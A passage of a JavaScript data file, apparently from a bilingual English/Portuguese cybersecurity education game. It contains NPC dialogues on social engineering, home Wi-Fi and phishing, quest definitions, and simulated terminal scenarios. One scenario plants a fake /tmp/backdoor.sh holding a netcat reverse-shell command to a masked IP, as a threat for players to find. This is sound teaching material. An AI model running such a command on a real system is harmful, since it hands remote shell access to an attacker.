      { id: 'complete', text: { en: "Enable MFA everywhere \u2014 it blocks 99.9% of automated attacks!", pt: "Ative MFA em todos os lugares \u2014 bloqueia 99.9% dos ataques automatizados!" }, next: null },
    ],
  },
  stranger_intro: {
    speaker: { en: '???', pt: '???' },
    nodes: [
      { id: 'start', text: { en: "Hey... I'm from IT. Emergency security audit. I need your credentials to verify your account.", pt: "Ei... Sou do TI. Auditoria de seguran\u00e7a emergencial. Preciso das suas credenciais para verificar sua conta." },
        choices: [
          { text: { en: "Sure, here they are", pt: "Claro, aqui est\u00e3o" }, next: 'fell', effect: { type: 'security', amount: -30 } },
          { text: { en: "No! Never sharing my password", pt: "N\u00e3o! Nunca compartilho minha senha" }, next: 'caught', effect: { type: 'xp', amount: 30 } },
        ],
      },
      { id: 'fell', text: { en: "You fell for SOCIAL ENGINEERING! I'm not from IT. NEVER share credentials with anyone!", pt: "Voc\u00ea caiu em ENGENHARIA SOCIAL! N\u00e3o sou do TI. NUNCA compartilhe credenciais com ningu\u00e9m!" }, next: 'lesson' },
      { id: 'caught', text: { en: "Impressive! No legitimate IT staff would ask for your password. That's Social Engineering 101.", pt: "Impressionante! Nenhum profissional de TI leg\u00edtimo pediria sua senha. Isso \u00e9 Engenharia Social 101." }, next: 'lesson' },
      { id: 'lesson', text: { en: "Social engineering exploits HUMAN trust. Always verify through official channels.", pt: "Engenharia social explora a CONFIAN\u00c7A humana. Sempre verifique por canais oficiais." }, next: null },
    ],
  },
  whitehat_intro: {
    speaker: { en: 'WhiteHat', pt: 'WhiteHat' },
    nodes: [
      { id: 'start', text: { en: "I used to hack... now I use my skills for good. Want to learn social engineering defense?", pt: "Eu costumava hackear... agora uso minhas habilidades para o bem. Quer aprender defesa contra engenharia social?" },
        choices: [
          { text: { en: "Yes, teach me!", pt: "Sim, me ensine!" }, next: 'l1', effect: { type: 'startQuest', questId: 'quest_social_eng' } },
          { text: { en: "Can I trust a former hacker?", pt: "Posso confiar em um ex-hacker?" }, next: 'trust' },
        ],
      },
      { id: 'trust', text: { en: "Fair skepticism! Knowledge of attack methods helps you defend against them.", pt: "Ceticismo justo! Conhecer m\u00e9todos de ataque ajuda a se defender." }, next: 'l1', effect: { type: 'startQuest', questId: 'quest_social_eng' } },
      { id: 'l1', text: { en: "PRETEXTING: Attackers create fake scenarios. Best defense?", pt: "PRETEXTING: Atacantes criam cen\u00e1rios falsos. Melhor defesa?" },
        choices: [
          { text: { en: "Verify through official channels", pt: "Verificar por canais oficiais" }, next: 'l1ok', effect: { type: 'xp', amount: 20 } },
          { text: { en: "Trust professional-sounding people", pt: "Confiar em quem parece profissional" }, next: 'l1bad', effect: { type: 'security', amount: -10 } },
        ],
      },
      { id: 'l1ok', text: { en: "Perfect! Never use contact info from the potential attacker.", pt: "Perfeito! Nunca use informa\u00e7\u00f5es de contato fornecidas pelo poss\u00edvel atacante." }, next: 'l2' },
      { id: 'l1bad', text: { en: "That's exactly what they train for! Always verify independently.", pt: "\u00c9 exatamente para isso que eles treinam! Sempre verifique de forma independente." }, next: 'l2' },
      { id: 'l2', text: { en: "TAILGATING: Someone follows you through a secure door. What do you do?", pt: "TAILGATING: Algu\u00e9m te segue por uma porta segura. O que voc\u00ea faz?" },
        choices: [
          { text: { en: "Hold the door open", pt: "Segurar a porta aberta" }, next: 'l2bad', effect: { type: 'security', amount: -15 } },
          { text: { en: "Ask them to badge in", pt: "Pedir que usem o crach\u00e1" }, next: 'l2ok', effect: { type: 'xp', amount: 25 } },
        ],
      },
      { id: 'l2ok', text: { en: "Excellent! Physical security matters. Never let someone bypass access controls.", pt: "Excelente! Seguran\u00e7a f\u00edsica importa. Nunca deixe algu\u00e9m burlar controles de acesso." }, next: 'complete', effect: { type: 'completeQuest', questId: 'quest_social_eng' } },
      { id: 'l2bad', text: { en: "Security breach! Physical access = total access. Always enforce badge-in.", pt: "Viola\u00e7\u00e3o de seguran\u00e7a! Acesso f\u00edsico = acesso total. Sempre exija o crach\u00e1." }, next: 'complete', effect: { type: 'completeQuest', questId: 'quest_social_eng' } },
      { id: 'complete', text: { en: "Social engineering training complete! Stay alert, verify everything!", pt: "Treinamento de engenharia social conclu\u00eddo! Fique alerta, verifique tudo!" }, next: null },
    ],
  },
  alice_intro: {
    speaker: { en: 'Alice', pt: 'Alice' },
    nodes: [
      { id: 'start', text: { en: "Help! My router still has the default password 'admin'. Is that bad?", pt: "Socorro! Meu roteador ainda tem a senha padr\u00e3o 'admin'. Isso \u00e9 ruim?" }, effect: { type: 'startQuest', questId: 'quest_home_security' },
        choices: [
          { text: { en: "Yes! Change it immediately!", pt: "Sim! Mude imediatamente!" }, next: 'ok1', effect: { type: 'xp', amount: 20 } },
          { text: { en: "It's fine at home", pt: "Em casa tudo bem" }, next: 'bad1', effect: { type: 'security', amount: -15 } },
        ],
      },
      { id: 'ok1', text: { en: "You're right! Default passwords are the first thing attackers try!", pt: "Voc\u00ea tem raz\u00e3o! Senhas padr\u00e3o s\u00e3o a primeira coisa que atacantes tentam!" }, next: 'q2' },
      { id: 'bad1', text: { en: "Actually, botnets scan for default credentials constantly!", pt: "Na verdade, botnets procuram credenciais padr\u00e3o constantemente!" }, next: 'q2' },
      { id: 'q2', text: { en: "Should I use WPA3 or leave Wi-Fi open for guests?", pt: "Devo usar WPA3 ou deixar o Wi-Fi aberto para visitantes?" },
        choices: [
          { text: { en: "WPA3 + guest network", pt: "WPA3 + rede de convidados" }, next: 'ok2', effect: { type: 'xp', amount: 25 } },
          { text: { en: "Open is fine at home", pt: "Aberto est\u00e1 OK em casa" }, next: 'bad2', effect: { type: 'security', amount: -20 } },
        ],
      },
      { id: 'ok2', text: { en: "Great advice! WPA3 + guest network keeps everyone safe.", pt: "\u00d3timo conselho! WPA3 + rede de convidados mant\u00e9m todos seguros." }, next: 'done', effect: { type: 'completeQuest', questId: 'quest_home_security' } },
      { id: 'bad2', text: { en: "No! Open Wi-Fi lets anyone intercept your data!", pt: "N\u00e3o! Wi-Fi aberto permite que qualquer um intercepte seus dados!" }, next: 'done', effect: { type: 'completeQuest', questId: 'quest_home_security' } },
      { id: 'done', text: { en: "Thanks! Home network security is important too!", pt: "Obrigada! Seguran\u00e7a da rede dom\u00e9stica tamb\u00e9m \u00e9 importante!" }, next: null },
    ],
  },
  firewall_intro: {
    speaker: { en: 'Firewall', pt: 'Firewall' },
    nodes: [
      { id: 'start', text: { en: "I am Firewall, guardian of the Digital Forest. Suspicious traffic detected. Help me!", pt: "Eu sou Firewall, guardi\u00e3o da Floresta Digital. Tr\u00e1fego suspeito detectado. Me ajude!" },
        choices: [
          { text: { en: "I'll help!", pt: "Vou ajudar!" }, next: 's1', effect: { type: 'startQuest', questId: 'quest_network' } },
          { text: { en: "How does network security work?", pt: "Como funciona a seguran\u00e7a de rede?" }, next: 'explain' },
        ],
      },
      { id: 'explain', text: { en: "Monitoring traffic, blocking unauthorized access, detecting anomalies. Firewalls, IDS/IPS, and encryption are key tools.", pt: "Monitorar tr\u00e1fego, bloquear acessos n\u00e3o autorizados, detectar anomalias. Firewalls, IDS/IPS e criptografia s\u00e3o ferramentas chave." }, next: 's1', effect: { type: 'startQuest', questId: 'quest_network' } },
      { id: 's1', text: { en: "Alert! Device scanning thousands of random ports. What attack is this?", pt: "Alerta! Dispositivo escaneando milhares de portas aleat\u00f3rias. Que ataque \u00e9 esse?" },
        choices: [
          { text: { en: "Port scanning - recon!", pt: "Port scanning - reconhecimento!" }, next: 's1ok', effect: { type: 'xp', amount: 25 } },
          { text: { en: "Normal browsing", pt: "Navega\u00e7\u00e3o normal" }, next: 's1bad', effect: { type: 'security', amount: -10 } },
        ],
      },
      { id: 's1ok', text: { en: "Correct! Port scanning finds open services. Block the IP and investigate!", pt: "Correto! Port scanning encontra servi\u00e7os abertos. Bloqueie o IP e investigue!" }, next: 'complete', effect: { type: 'completeQuest', questId: 'quest_network' } },
      { id: 's1bad', text: { en: "No! Normal browsing uses ports 80/443. Scanning thousands of ports is clearly recon!", pt: "N\u00e3o! Navega\u00e7\u00e3o normal usa portas 80/443. Escanear milhares de portas \u00e9 claramente reconhecimento!" }, next: 'complete', effect: { type: 'completeQuest', questId: 'quest_network' } },
      { id: 'complete', text: { en: "The forest is safer now! Monitor traffic and always question anomalies.", pt: "A floresta est\u00e1 mais segura agora! Monitore o tr\u00e1fego e sempre questione anomalias." }, next: null },
    ],
  },
  detective_intro: {
    speaker: { en: 'Det. Maria', pt: 'Det. Maria' },
    nodes: [
      { id: 'start', text: { en: "Agent! We have a security incident. Multiple servers compromised. I need you to investigate the Data Center.", pt: "Agente! Temos um incidente de seguran\u00e7a. M\u00faltiplos servidores comprometidos. Preciso que investigue o Data Center." },
        choices: [
          { text: { en: "On it! What should I look for?", pt: "Estou nessa! O que devo procurar?" }, next: 'brief', effect: { type: 'startQuest', questId: 'quest_incident_response' } },
          { text: { en: "What happened exactly?", pt: "O que aconteceu exatamente?" }, next: 'detail' },
        ],
      },
      { id: 'detail', text: { en: "Unusual encrypted traffic to external servers at 3 AM, from executive accounts. Classic data exfiltration pattern.", pt: "Tr\u00e1fego criptografado incomum para servidores externos \u00e0s 3 da manh\u00e3, de contas executivas. Padr\u00e3o cl\u00e1ssico de exfiltra\u00e7\u00e3o de dados." }, next: 'brief', effect: { type: 'startQuest', questId: 'quest_incident_response' } },
      { id: 'brief', text: { en: "Go to the Data Center north of town. Use the terminal to run a security audit: check logs, scan for threats, enable the firewall. Then file a report.", pt: "V\u00e1 ao Data Center ao norte da cidade. Use o terminal para uma auditoria: verifique logs, escaneie amea\u00e7as, ative o firewall. Depois registre o relat\u00f3rio." }, next: null },
    ],
  },
  vendor_intro: {
    speaker: { en: 'Byte', pt: 'Byte' },
    nodes: [
      { id: 'start', text: { en: "Welcome to Byte's Tech Shop! I sell security equipment. Complete missions to earn gear, or check what's in stock!", pt: "Bem-vindo \u00e0 Loja Tech do Byte! Vendo equipamentos de seguran\u00e7a. Complete miss\u00f5es para ganhar itens, ou veja o estoque!" },
        choices: [
          { text: { en: "Show me your stock", pt: "Me mostre o estoque" }, next: 'shop' },
          { text: { en: "Any tips for a new agent?", pt: "Alguma dica para um agente novo?" }, next: 'tips' },
        ],
      },
      { id: 'shop', text: { en: "I've got Scanners, Shields, VPN Tokens, and more. Earn them by completing quests! The best gear needs higher security clearance.", pt: "Tenho Scanners, Escudos, Tokens VPN e mais. Ganhe-os completando miss\u00f5es! Os melhores itens precisam de n\u00edvel mais alto." }, next: null },
      { id: 'tips', text: { en: "Start with the Training Center for basics. Then do main missions for the best equipment rewards. Each tool gives you stat boosts for harder challenges!", pt: "Comece no Centro de Treinamento para o b\u00e1sico. Depois fa\u00e7a miss\u00f5es principais para as melhores recompensas. Cada ferramenta d\u00e1 b\u00f4nus de stats para desafios mais dif\u00edceis!" }, next: null },
    ],
  },
  sysadmin_intro: {
    speaker: { en: 'Root', pt: 'Root' },
    nodes: [
      { id: 'start', text: { en: "Our main server was breached! Someone exploited an unpatched vulnerability. I need help securing it.", pt: "Nosso servidor principal foi invadido! Algu\u00e9m explorou uma vulnerabilidade n\u00e3o corrigida. Preciso de ajuda para proteg\u00ea-lo." },
        choices: [
          { text: { en: "I'll help secure the server!", pt: "Vou ajudar a proteger o servidor!" }, next: 'task', effect: { type: 'startQuest', questId: 'quest_server_breach' } },
          { text: { en: "How did they get in?", pt: "Como eles entraram?" }, next: 'explain' },
        ],
      },
      { id: 'explain', text: { en: "An unpatched Apache server on port 8080 with a known CVE. Always patch your systems! Go to the Server Room and use the terminal to scan and fix it.", pt: "Um servidor Apache n\u00e3o atualizado na porta 8080 com uma CVE conhecida. Sempre atualize seus sistemas! V\u00e1 \u00e0 Sala de Servidores e use o terminal para escanear e corrigir." }, next: 'task', effect: { type: 'startQuest', questId: 'quest_server_breach' } },
      { id: 'task', text: { en: "Head to the Server Room east of here. Access the terminal: run nmap to find open ports, check the logs, enable the firewall, and file a report.", pt: "V\u00e1 \u00e0 Sala de Servidores a leste daqui. Acesse o terminal: execute nmap para encontrar portas abertas, verifique os logs, ative o firewall e registre um relat\u00f3rio." }, next: null },
    ],
  },
  nurse_intro: {
    speaker: { en: 'Nurse Ana', pt: 'Enfermeira Ana' },
    nodes: [
      { id: 'start', text: { en: "We have patients who fell for online scams and need help recovering. Can you assist?", pt: "Temos pacientes que ca\u00edram em golpes online e precisam de ajuda para se recuperar. Pode ajudar?" },
        choices: [
          { text: { en: "I'll help the victims!", pt: "Vou ajudar as v\u00edtimas!" }, next: 'task', effect: { type: 'startQuest', questId: 'quest_scam_victim' } },
          { text: { en: "What kinds of scams?", pt: "Que tipos de golpes?" }, next: 'detail' },
        ],
      },
      { id: 'detail', text: { en: "Fake tech support calls, romance scams, crypto fraud... Talk to Alice in Residential \u2014 she recently fell for a phishing scheme. Then visit the Dark Alley to investigate the source.", pt: "Falso suporte t\u00e9cnico, golpes rom\u00e2nticos, fraude de cripto... Fale com Alice no Residencial \u2014 ela caiu em um phishing recentemente. Depois visite o Beco Escuro para investigar a origem." }, next: 'task', effect: { type: 'startQuest', questId: 'quest_scam_victim' } },
      { id: 'task', text: { en: "Help the victims: talk to Alice in Residential, then investigate the Dark Alley suspects. Report back to the Police Station when done.", pt: "Ajude as v\u00edtimas: fale com Alice no Residencial, depois investigue os suspeitos do Beco Escuro. Reporte \u00e0 Pol\u00edcia quando terminar." }, next: null },
    ],
  },
  intern_intro: {
    speaker: { en: 'Kim', pt: 'Kim' },
    nodes: [
      { id: 'start', text: { en: "Help! I think my workstation has malware! I clicked a suspicious attachment and now my computer is acting weird.", pt: "Socorro! Acho que minha esta\u00e7\u00e3o de trabalho tem malware! Cliquei em um anexo suspeito e agora meu computador est\u00e1 estranho." },
        choices: [
          { text: { en: "Let me check the terminal", pt: "Deixe-me verificar no terminal" }, next: 'task', effect: { type: 'startQuest', questId: 'quest_find_malware' } },
          { text: { en: "What did you click?", pt: "No que voc\u00ea clicou?" }, next: 'detail' },
        ],
      },
      { id: 'detail', text: { en: "A 'cool screensaver.exe' from a colleague's email. But their account was probably hacked! Can you enter the CyberCorp office and use the terminal to clean it?", pt: "Um 'screensaver legal.exe' do e-mail de um colega. Mas a conta dele provavelmente foi hackeada! Pode entrar no escrit\u00f3rio da CyberCorp e usar o terminal para limpar?" }, next: 'task', effect: { type: 'startQuest', questId: 'quest_find_malware' } },
      { id: 'task', text: { en: "Go inside CyberCorp HQ. Access the terminal, run an antivirus scan, check /tmp for suspicious files, and change the compromised passwords.", pt: "Entre na CyberCorp QG. Acesse o terminal, execute um antiv\u00edrus, verifique /tmp para arquivos suspeitos e mude as senhas comprometidas." }, next: null },
    ],
  },
  prof_mesh_intro: {
    speaker: { en: 'Prof. Mesh', pt: 'Prof. Mesh' },
    nodes: [
      { id: 'start', text: { en: "Welcome to the Security University! I teach advanced network defense. Ready for a challenge?", pt: "Bem-vindo \u00e0 Universidade de Seguran\u00e7a! Ensino defesa de rede avan\u00e7ada. Pronto para um desafio?" },
        choices: [
          { text: { en: "Bring it on!", pt: "Manda ver!" }, next: 'task', effect: { type: 'startQuest', questId: 'quest_advanced_network' } },
          { text: { en: "What will I learn?", pt: "O que vou aprender?" }, next: 'preview' },
        ],
      },
      { id: 'preview', text: { en: "Network monitoring, intrusion detection, traffic analysis. Go to the Training Center and use the terminal for hands-on practice.", pt: "Monitoramento de rede, detec\u00e7\u00e3o de intrus\u00e3o, an\u00e1lise de tr\u00e1fego. V\u00e1 ao Centro de Treinamento e use o terminal para pr\u00e1tica." }, next: 'task', effect: { type: 'startQuest', questId: 'quest_advanced_network' } },
      { id: 'task', text: { en: "Enter the Training Center and use the terminal. Run netstat to check connections, nmap the internal network, and review the security logs.", pt: "Entre no Centro de Treinamento e use o terminal. Execute netstat para verificar conex\u00f5es, nmap na rede interna e revise os logs de seguran\u00e7a." }, next: null },
    ],
  },
  informant_talk: {
    speaker: { en: 'Shadow', pt: 'Shadow' },
    nodes: [
      { id: 'start', text: { en: "Psst... you look like you know your way around a terminal. The abandoned building has a hidden server running in the basement. Someone set up a backdoor and is exfiltrating data through it.", pt: "Psst... voc\u00ea parece saber mexer em um terminal. O pr\u00e9dio abandonado tem um servidor escondido no por\u00e3o. Algu\u00e9m instalou um backdoor e est\u00e1 exfiltrando dados atrav\u00e9s dele." },
        choices: [
          { text: { en: "How do you know this?", pt: "Como voc\u00ea sabe disso?" }, next: 'explain' },
          { text: { en: "I'll investigate.", pt: "Vou investigar." }, next: 'tip' },
        ],
      },
      { id: 'explain', text: { en: "I used to run with those hackers. Got out before things went too far. They left traces \u2014 encrypted traffic at odd hours, power spikes in the building. The server is hidden behind a false wall.", pt: "Eu costumava andar com esses hackers. Sa\u00ed antes que as coisas fossem longe demais. Eles deixaram rastros \u2014 tr\u00e1fego criptografado em hor\u00e1rios estranhos, picos de energia no pr\u00e9dio. O servidor est\u00e1 escondido atr\u00e1s de uma parede falsa." }, next: 'tip' },
      { id: 'tip', text: { en: "Check the abandoned building at night. Look for unusual network traffic. The backdoor uses port 31337 \u2014 a classic hacker signature. Be careful, and report what you find to the police.", pt: "Verifique o pr\u00e9dio abandonado \u00e0 noite. Procure tr\u00e1fego de rede incomum. O backdoor usa a porta 31337 \u2014 uma assinatura hacker cl\u00e1ssica. Tenha cuidado e reporte o que encontrar \u00e0 pol\u00edcia." }, next: null },
    ],
  },
  village_elder_talk: {
    speaker: { en: 'Elder Sage', pt: 'Anci\u00e3o S\u00e1bio' },
    nodes: [
      { id: 'start', text: { en: "Welcome, traveler, to our humble village. Even here in the countryside, the threats of the digital world reach us.", pt: "Bem-vindo, viajante, \u00e0 nossa humilde vila. Mesmo aqui no campo, as amea\u00e7as do mundo digital nos alcan\u00e7am." },
        choices: [
          { text: { en: "What threats reach you here?", pt: "Que amea\u00e7as chegam aqui?" }, next: 'threats' },
          { text: { en: "How can I help?", pt: "Como posso ajudar?" }, next: 'help' },
        ],
      },
      { id: 'threats', text: { en: "Scammers call our villagers pretending to be the bank. Fake emails trick farmers into giving away their savings. Even our village shop got a fraudulent payment terminal. The city teaches technology, but we must teach caution.", pt: "Golpistas ligam para nossos moradores fingindo ser do banco. E-mails falsos enganam fazendeiros para entregar suas economias. At\u00e9 a loja da vila recebeu um terminal de pagamento fraudulento. A cidade ensina tecnologia, mas n\u00f3s devemos ensinar cautela." }, next: 'wisdom' },
      { id: 'help', text: { en: "Spread the word about digital safety. Teach the farmers to verify before they trust. Tell the shopkeeper to check her payment systems. Knowledge is the strongest firewall.", pt: "Espalhe a palavra sobre seguran\u00e7a digital. Ensine os fazendeiros a verificar antes de confiar. Diga \u00e0 lojista para checar seus sistemas de pagamento. Conhecimento \u00e9 o firewall mais forte." }, next: 'wisdom' },
      { id: 'wisdom', text: { en: "Remember: security is not just for the city. Every connected device, every online account, every person \u2014 they all need protection. Stay vigilant, young agent.", pt: "Lembre-se: seguran\u00e7a n\u00e3o \u00e9 s\u00f3 para a cidade. Cada dispositivo conectado, cada conta online, cada pessoa \u2014 todos precisam de prote\u00e7\u00e3o. Fique vigilante, jovem agente." }, next: null },
    ],
  },
  village_farmer_talk: {
    speaker: { en: 'Farmer Joe', pt: 'Fazendeiro Jos\u00e9' },
    nodes: [
      { id: 'start', text: { en: "Howdy! I got this strange email saying I won a new tractor. All I need to do is click a link and enter my bank details. Sounds great, right?", pt: "Ol\u00e1! Recebi um e-mail estranho dizendo que ganhei um trator novo. S\u00f3 preciso clicar num link e colocar meus dados banc\u00e1rios. Parece \u00f3timo, n\u00e9?" },
        choices: [
          { text: { en: "That's a scam! Don't click it!", pt: "Isso \u00e9 um golpe! N\u00e3o clique!" }, next: 'warned', effect: { type: 'xp', amount: 15 } },
          { text: { en: "Sounds legit, go for it!", pt: "Parece leg\u00edtimo, vai em frente!" }, next: 'bad', effect: { type: 'security', amount: -10 } },
        ],
      },
      { id: 'warned', text: { en: "Really? Dang, I almost fell for it! I guess if something sounds too good to be true, it probably is. Thanks for the warning, friend!", pt: "S\u00e9rio? Puxa, quase ca\u00ed nessa! Acho que se algo parece bom demais pra ser verdade, provavelmente \u00e9. Obrigado pelo aviso, amigo!" }, next: 'lesson' },
      { id: 'bad', text: { en: "Wait... I clicked the link and now my bank account is empty! I should have been more careful. Never trust unexpected prizes!", pt: "Espera... eu cliquei no link e agora minha conta banc\u00e1ria est\u00e1 vazia! Eu deveria ter sido mais cuidadoso. Nunca confie em pr\u00eamios inesperados!" }, next: 'lesson' },
      { id: 'lesson', text: { en: "I learned my lesson: never click links in suspicious emails, and always verify offers through official channels. Even us farmers need cybersecurity!", pt: "Aprendi a li\u00e7\u00e3o: nunca clicar em links de e-mails suspeitos, e sempre verificar ofertas por canais oficiais. At\u00e9 n\u00f3s fazendeiros precisamos de seguran\u00e7a cibern\u00e9tica!" }, next: null },
    ],
  },
};

// --- Quests ---
export const QUESTS = {
  quest_orientation:        { id: 'quest_orientation', title: { en: 'Welcome to CyberCity', pt: 'Bem-vindo a CyberCity' }, description: { en: 'Explore and meet the security team.', pt: 'Explore e conhe\u00e7a a equipe de seguran\u00e7a.' }, category: 'main', phase: 'orientation', xpReward: 50, securityReward: 10 },
  quest_incident_response:  { id: 'quest_incident_response', title: { en: 'Incident Response', pt: 'Resposta a Incidentes' }, description: { en: 'Investigate the Data Center breach.', pt: 'Investigue a viola\u00e7\u00e3o do Data Center.' }, category: 'main', phase: 'incident_response', xpReward: 200, securityReward: 25, equipmentReward: 'incident_response_kit', steps: [
    { type: 'goto', target: 'DATA_CENTER', description: { en: 'Go to the Data Center', pt: 'V\u00e1 ao Data Center' } },
    { type: 'terminal', target: 'data_center', description: { en: 'Use terminal to audit the servers', pt: 'Use o terminal para auditar os servidores' } },
    { type: 'talk', target: 'detective_maria', description: { en: 'Report back to Det. Maria', pt: 'Reporte \u00e0 Det. Maria' } },
  ]},
  quest_server_breach:      { id: 'quest_server_breach', title: { en: 'Patch the Breach', pt: 'Corrija a Brecha' }, description: { en: 'Secure the compromised server.', pt: 'Proteja o servidor comprometido.' }, category: 'main', phase: 'incident_response', xpReward: 180, securityReward: 20, equipmentReward: 'network_monitor', steps: [
    { type: 'goto', target: 'SERVER_ROOM', description: { en: 'Go to the Server Room', pt: 'V\u00e1 \u00e0 Sala de Servidores' } },
    { type: 'terminal', target: 'server_room', description: { en: 'Use terminal to fix the server', pt: 'Use o terminal para corrigir o servidor' } },
  ]},
  quest_scam_victim:        { id: 'quest_scam_victim', title: { en: 'Scam Recovery', pt: 'Recupera\u00e7\u00e3o de Golpe' }, description: { en: 'Help victims recover from scams.', pt: 'Ajude v\u00edtimas a se recuperar de golpes.' }, category: 'main', phase: 'social_engineering', xpReward: 150, securityReward: 20, equipmentReward: 'advanced_antivirus' },
  quest_find_malware:       { id: 'quest_find_malware', title: { en: 'Malware Hunter', pt: 'Ca\u00e7ador de Malware' }, description: { en: 'Clean malware from the office workstation.', pt: 'Limpe malware da esta\u00e7\u00e3o de trabalho.' }, category: 'main', phase: 'incident_response', xpReward: 160, securityReward: 20, equipmentReward: 'pentest_toolkit', steps: [
    { type: 'goto', target: 'OFFICE', description: { en: 'Go to CyberCorp HQ', pt: 'V\u00e1 \u00e0 CyberCorp QG' } },
    { type: 'terminal', target: 'office_hq', description: { en: 'Use terminal to scan and clean', pt: 'Use o terminal para escanear e limpar' } },
  ]},
  quest_password:           { id: 'quest_password', title: { en: 'Password Fortress', pt: 'Fortaleza de Senhas' }, description: { en: 'Learn password security.', pt: 'Aprenda seguran\u00e7a de senhas.' }, category: 'secondary', phase: 'passwords', xpReward: 100, securityReward: 15, equipmentReward: 'vpn_token' },
  quest_phishing:           { id: 'quest_phishing', title: { en: 'Phishing Detection', pt: 'Detec\u00e7\u00e3o de Phishing' }, description: { en: 'Identify phishing emails.', pt: 'Identifique e-mails de phishing.' }, category: 'secondary', phase: 'phishing', xpReward: 120, securityReward: 20, equipmentReward: 'encryption_key' },
  quest_mfa:                { id: 'quest_mfa', title: { en: 'Double Lock', pt: 'Trava Dupla' }, description: { en: 'Learn multi-factor authentication.', pt: 'Aprenda autentica\u00e7\u00e3o multifator.' }, category: 'secondary', phase: 'mfa', xpReward: 100, securityReward: 15 },
  quest_social_eng:         { id: 'quest_social_eng', title: { en: 'The Human Firewall', pt: 'O Firewall Humano' }, description: { en: 'Learn social engineering defense.', pt: 'Aprenda defesa contra engenharia social.' }, category: 'secondary', phase: 'social_engineering', xpReward: 150, securityReward: 20, equipmentReward: 'soc_analyst_badge' },
  quest_home_security:      { id: 'quest_home_security', title: { en: 'Home Sweet Secure', pt: 'Lar Doce Seguro' }, description: { en: 'Help Alice secure her home network.', pt: 'Ajude Alice a proteger sua rede dom\u00e9stica.' }, category: 'secondary', phase: 'general', xpReward: 80, securityReward: 10 },
  quest_network:            { id: 'quest_network', title: { en: 'Forest Firewall', pt: 'Firewall da Floresta' }, description: { en: 'Detect network threats in the Digital Forest.', pt: 'Detecte amea\u00e7as de rede na Floresta Digital.' }, category: 'secondary', phase: 'general', xpReward: 130, securityReward: 20 },
  quest_advanced_network:   { id: 'quest_advanced_network', title: { en: 'Advanced Network Defense', pt: 'Defesa de Rede Avan\u00e7ada' }, description: { en: 'Master advanced network security.', pt: 'Domine seguran\u00e7a de rede avan\u00e7ada.' }, category: 'secondary', phase: 'advanced_security', xpReward: 200, securityReward: 25, equipmentReward: 'white_hat_badge', steps: [
    { type: 'goto', target: 'TRAINING', description: { en: 'Go to the Training Center', pt: 'V\u00e1 ao Centro de Treinamento' } },
    { type: 'terminal', target: 'training_main', description: { en: 'Complete network monitoring exercises', pt: 'Complete exerc\u00edcios de monitoramento de rede' } },
  ]},
  quest_secret_hacker: {
    id: 'quest_secret_hacker',
    title: { en: 'The Hidden Backdoor', pt: 'A Porta dos Fundos Secreta' },
    description: { en: 'Discover the hidden server in the abandoned building', pt: 'Descubra o servidor escondido no pr\u00e9dio abandonado' },
    category: 'secret',
    phase: 'advanced_security',
    xpReward: 300,
    securityReward: 25,
    steps: [
      { type: 'goto', target: 'DARK_ALLEY', description: { en: 'Investigate the dark alley', pt: 'Investigue o beco escuro' } },
      { type: 'talk', target: 'informant', description: { en: 'Talk to the informant', pt: 'Fale com o informante' } },
    ],
  },
};

// --- Terminal Scenarios ---
export const TERMINAL_SCENARIOS = {
  security_audit: {
    welcomeMessage: { en: 'Connected to CYBERCORP-SRV01. Running security audit...', pt: 'Conectado a CYBERCORP-SRV01. Executando auditoria de seguran\u00e7a...' },
    startDir: '/home/admin',
    filesystem: {
      '/home/admin': [{ name: 'notes.txt', type: 'file', content: { en: 'Remember: check port 8080 and review auth.log', pt: 'Lembrete: verificar porta 8080 e revisar auth.log' } }],
      '/var/log': [
        { name: 'auth.log', type: 'file', content: { en: '[ALERT] Multiple failed SSH attempts from 185.143.xx.xx\n[ALERT] Successful login from unknown IP at 03:14\n[WARN] Root escalation detected\n[INFO] Password changed for admin', pt: '[ALERTA] M\u00faltiplas tentativas SSH falhas de 185.143.xx.xx\n[ALERTA] Login bem-sucedido de IP desconhecido \u00e0s 03:14\n[AVISO] Escala\u00e7\u00e3o de root detectada\n[INFO] Senha alterada para admin' } },
        { name: 'syslog', type: 'file', content: { en: 'System running normally. Last reboot: 48 days ago.', pt: 'Sistema funcionando normalmente. \u00daltimo rein\u00edcio: 48 dias atr\u00e1s.' } },
      ],
      '/tmp': [
        { name: 'backdoor.sh', type: 'file', suspicious: true, content: { en: '#!/bin/bash\n# Reverse shell - MALICIOUS\nnc -e /bin/sh 185.143.xx.xx 4444', pt: '#!/bin/bash\n# Shell reverso - MALICIOSO\nnc -e /bin/sh 185.143.xx.xx 4444' }, size: '2KB' },
      ],
    },
    networkHosts: {
      'localhost': { latency: '0.1ms', ports: [
        { port: 22, state: 'open', service: 'SSH', suspicious: false },
        { port: 80, state: 'open', service: 'HTTP', suspicious: false },
        { port: 443, state: 'open', service: 'HTTPS', suspicious: false },
        { port: 4444, state: 'open', service: 'UNKNOWN', suspicious: true },
        { port: 8080, state: 'open', service: 'HTTP-ALT', suspicious: true },
      ], sshAccess: true },
    },
    connections: [
      { proto: 'tcp', local: '0.0.0.0:22', foreign: '0.0.0.0:*', state: 'LISTEN', suspicious: false },
      { proto: 'tcp', local: '0.0.0.0:80', foreign: '0.0.0.0:*', state: 'LISTEN', suspicious: false },
      { proto: 'tcp', local: '10.0.0.5:4444', foreign: '185.143.12.33:9999', state: 'ESTABLISHED', suspicious: true },
    ],
    threats: [{ name: 'Backdoor.Linux.ReverseShell', path: '/tmp/backdoor.sh' }],
    logs: [
      { time: '03:12', level: 'WARN', message: 'Failed SSH login attempt x42 from 185.143.xx.xx' },
      { time: '03:14', level: 'ALERT', message: 'Successful SSH login from 185.143.xx.xx' },
      { time: '03:15', level: 'CRIT', message: 'Root privilege escalation detected' },
      { time: '03:17', level: 'ALERT', message: 'Outbound connection to 185.143.12.33:9999' },
      { time: '03:20', level: 'INFO', message: 'Large data transfer initiated (4.2GB)' },
    ],
    objectives: [
      { action: 'nmap', target: 'localhost', description: { en: 'Scan for open ports', pt: 'Escanear portas abertas' } },
      { action: 'logs', target: '--check', description: { en: 'Check security logs', pt: 'Verificar logs de seguran\u00e7a' } },
      { action: 'firewall', target: '--enable', description: { en: 'Enable the firewall', pt: 'Ativar o firewall' } },
      { action: 'report', description: { en: 'File an incident report', pt: 'Registrar relat\u00f3rio de incidente' } },
    ],
  },
  malware_hunt: {
    welcomeMessage: { en: 'Connected to WORKSTATION-KIM. Investigating malware infection...', pt: 'Conectado a WORKSTATION-KIM. Investigando infec\u00e7\u00e3o por malware...' },
    startDir: '/home/kim',
    filesystem: {
      '/home/kim': [
        { name: 'documents', type: 'dir' },
        { name: 'downloads', type: 'dir' },
      ],
      '/home/kim/downloads': [
